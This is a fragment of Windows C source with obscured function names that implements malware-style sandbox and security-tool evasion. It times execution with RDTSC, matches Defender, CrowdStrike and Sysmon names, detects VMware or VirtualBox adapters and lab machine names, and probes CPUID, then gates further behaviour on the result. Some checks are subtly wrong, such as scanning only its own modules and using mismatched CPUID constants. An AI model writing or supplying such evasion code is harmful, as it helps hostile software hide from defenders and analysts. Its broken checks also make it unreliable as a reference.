#include <windows.h>
#include <stdio.h>
#include <time.h>
#include <string.h>
#include <winternl.h>
#include <intrin.h>
#include <psapi.h>
#ifdef BUILDING_DLL
#define DLL_EXPORT __declspec(dllexport)
#else
#define DLL_EXPORT __declspec(dllimport)
#endif
const char* _m1[]={"MsMpEng.exe","NisSrv.exe","Sense.exe","csagent.sys","csagentloader.exe","sysmon64.exe","sysmon.exe",NULL};
unsigned long long _r1(){return __rdtsc();}
int _a1(){
    unsigned long long s=_r1();
    volatile int d=0;
    for(int i=0;i<1000000;i++)d+=i%10;
    unsigned long long c=__rdtsc()-s;
    return (c>500000000ULL||c<80000000ULL);
}
int _a2(){
    HMODULE h[1024]; DWORD n;
    if(EnumProcessModules(GetCurrentProcess(),h,sizeof(h),&n)){
        for(unsigned int i=0;i<(n/sizeof(HMODULE));i++){
            char m[MAX_PATH];
            if(GetModuleFileNameExA(GetCurrentProcess(),h[i],m,sizeof(m))){
                char* p=strrchr(m,'\\');
                if(p){
                    for(int j=0;_m1[j];j++) if(strstr(p+1,_m1[j]))return 1;
                }
            }
        }
    }
    return 0;
}
int _a3(){
    DISPLAY_DEVICEA d; d.cb=sizeof(d);
    if(EnumDisplayDevicesA(NULL,0,&d,0)){
        if(strstr(d.DeviceString,"Microsoft Basic Display Adapter")||strstr(d.DeviceString,"VMware")||strstr(d.DeviceString,"VirtualBox")) return 1;
    }
    return 0;
}
int _a4(){
    char s[256]; DWORD n=sizeof(s);
    if(GetComputerNameA(s,&n)){ if(strstr(s,"VMWARE")||strstr(s,"VBOX")||strstr(s, "LAB")) return 1; }
    int c[4]; __cpuid(c,0x40000000);
    if(c[1]==0x564D5868 && c[2]==0x56564145 && c[3]==0x72656B01) return 1;
    return 0;
}
int _g1(int* _g2){
    srand((unsigned)time(NULL));
    if(_a1()||_a2()||_a3()||_a4()){*_g2=1; return 0;}
    *_g2=0; return 1;
}
